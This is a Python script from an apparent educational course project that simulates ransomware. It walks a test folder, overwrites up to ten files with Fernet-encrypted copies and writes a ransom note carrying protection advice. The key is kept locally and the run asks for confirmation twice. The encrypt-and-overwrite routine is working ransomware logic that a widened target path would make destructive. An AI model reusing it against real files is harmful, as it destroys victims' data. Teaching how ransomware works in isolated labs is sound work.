"""
RANSOMWARE SIMULADO - FINS EDUCACIONAIS APENAS
=============================================
ATENÇÃO: Execute apenas em ambiente controlado!
Este código demonstra como ransomwares criptografam arquivos.
"""

from cryptography.fernet import Fernet
import os
import sys
from datetime import datetime

# Configurações de segurança
TEST_DIR = "./test_files"  # Diretório seguro para testes
MAX_FILES = 10  # Limite de arquivos para processar
KEY_FILE = "encryption_key.key"  # Arquivo com chave (GUARDAR!)

class RansomwareSimulator:
    """
    Simula comportamento de ransomware educacional.
    Apenas criptografa arquivos na pasta test_files/
    """
    
    def __init__(self):
        self.key = None
        self.cipher = None
        self.encrypted_files = []
        
    def generate_key(self):
        """Gera chave de criptografia Fernet (AES-128)"""
        self.key = Fernet.generate_key()
        self.cipher = Fernet(self.key)
        
        # Salva chave localmente (em ataque real, seria enviada ao atacante)
        with open(KEY_FILE, 'wb') as key_file:
            key_file.write(self.key)
        
        print(f"[✓] Chave gerada e salva em: {KEY_FILE}")
        print(f"[!] GUARDE ESTA CHAVE PARA DESCRIPTOGRAFAR!")
        
    def find_target_files(self):
        """Encontra arquivos para criptografar"""
        if not os.path.exists(TEST_DIR):
            print(f"[!] Erro: Diretório {TEST_DIR} não encontrado!")
            print(f"[!] Crie o diretório e adicione arquivos de teste primeiro.")
            sys.exit(1)
        
        target_files = []
        extensions = ['.txt', '.pdf', '.docx', '.jpg', '.png']
        
        for root, dirs, files in os.walk(TEST_DIR):
            for file in files:
                if any(file.endswith(ext) for ext in extensions):
                    filepath = os.path.join(root, file)
                    target_files.append(filepath)
                    
                    if len(target_files) >= MAX_FILES:
                        break
        
        return target_files
    
    def encrypt_file(self, filepath):
        """Criptografa um arquivo individual"""
        try:
            # Lê conteúdo original
            with open(filepath, 'rb') as f:
                file_data = f.read()
            
            # Criptografa
            encrypted_data = self.cipher.encrypt(file_data)
            
            # Sobrescreve arquivo com versão criptografada
            with open(filepath, 'wb') as f:
                f.write(encrypted_data)
            
            self.encrypted_files.append(filepath)
            return True
            
        except Exception as e:
            print(f"[✗] Erro ao criptografar {filepath}: {e}")
            return False
    
    def encrypt_all_files(self):
        """Criptografa todos os arquivos alvo"""
        target_files = self.find_target_files()
        
        if not target_files:
            print("[!] Nenhum arquivo encontrado para criptografar!")
            return
        
        print(f"\n[→] Encontrados {len(target_files)} arquivos")
        print("[→] Iniciando criptografia...\n")
        
        for filepath in target_files:
            filename = os.path.basename(filepath)
            if self.encrypt_file(filepath):
                print(f"[✓] Criptografado: {filename}")
            else:
                print(f"[✗] Falha: {filename}")
        
        print(f"\n[✓] Total criptografado: {len(self.encrypted_files)} arquivos")
    
    def create_ransom_note(self):
        """Cria nota de resgate (simulada)"""
        note_content = f"""
╔══════════════════════════════════════════════════════════╗
║                 ⚠️  SEUS ARQUIVOS FORAM CRIPTOGRAFADOS  ⚠️ ║
╚══════════════════════════════════════════════════════════╝

🔒 O que aconteceu?
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Todos os seus arquivos importantes foram criptografados com
algoritmo militar AES-128. Você não pode acessá-los sem a
chave de descriptografia que está em nosso poder.

📁 Arquivos afetados: {len(self.encrypted_files)}
⏰ Data/Hora: {datetime.now().strftime("%d/%m/%Y %H:%M:%S")}

💰 Como recuperar seus arquivos?
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Esta é uma SIMULAÇÃO educacional. Em um ataque real:
1. Você seria instruído a pagar resgate (geralmente em Bitcoin)
2. Pagamento não garante recuperação dos dados
3. Alimenta crime organizado e novos ataques

✅ Como se recuperar desta simulação:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Execute o script decryptor.py para descriptografar seus arquivos.
A chave está salva localmente em: {KEY_FILE}

🛡️ Como se proteger de ransomware real:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
• Mantenha BACKUPS regulares (3-2-1 rule)
• Atualize sistema e software sempre
• Use antivírus com proteção anti-ransomware
• Não abra anexos de emails suspeitos
• Não clique em links desconhecidos
• Use autenticação multifator (MFA)
• Segmente sua rede adequadamente

⚠️ LEMBRE-SE: NUNCA PAGUE RESGATES REAIS!
Contate autoridades e profissionais de segurança.

════════════════════════════════════════════════════════════
        Este é um projeto EDUCACIONAL - DIO Python
════════════════════════════════════════════════════════════
"""
        
        note_path = os.path.join(TEST_DIR, "RANSOMWARE_NOTE.txt")
        with open(note_path, 'w', encoding='utf-8') as f:
            f.write(note_content)
        
        print(f"\n[✓] Nota de resgate criada: {note_path}")
        print("\n" + "="*60)
        print(note_content)
        print("="*60)

def main():
    """Função principal"""
    print("""
╔═══════════════════════════════════════════════════════════╗
║         SIMULADOR DE RANSOMWARE - FINS EDUCACIONAIS       ║
║                      ⚠️  ATENÇÃO  ⚠️                        ║
╚═══════════════════════════════════════════════════════════╝

Este programa demonstra como ransomwares funcionam.
Execute APENAS em ambiente controlado e isolado!

Diretório alvo: {0}
Limite de arquivos: {1}
    """.format(TEST_DIR, MAX_FILES))
    
    # Confirmação de segurança
    confirm = input("\n[?] Você está em ambiente seguro? (sim/não): ").lower()
    if confirm != 'sim':
        print("[!] Operação cancelada. Execute apenas em ambiente controlado!")
        sys.exit(0)
    
    confirm2 = input("[?] Tem certeza que deseja continuar? (sim/não): ").lower()
    if confirm2 != 'sim':
        print("[!] Operação cancelada.")
        sys.exit(0)
    
    # Executa ransomware
    print("\n[→] Iniciando simulação de ransomware...\n")
    
    ransomware = RansomwareSimulator()
    ransomware.generate_key()
    ransomware.encrypt_all_files()
    ransomware.create_ransom_note()
    
    print("\n[✓] Simulação concluída!")
    print(f"[!] Para descriptografar, execute: python decryptor.py")
    print(f"[!] Chave salva em: {KEY_FILE}")

if __name__ == "__main__":
    main()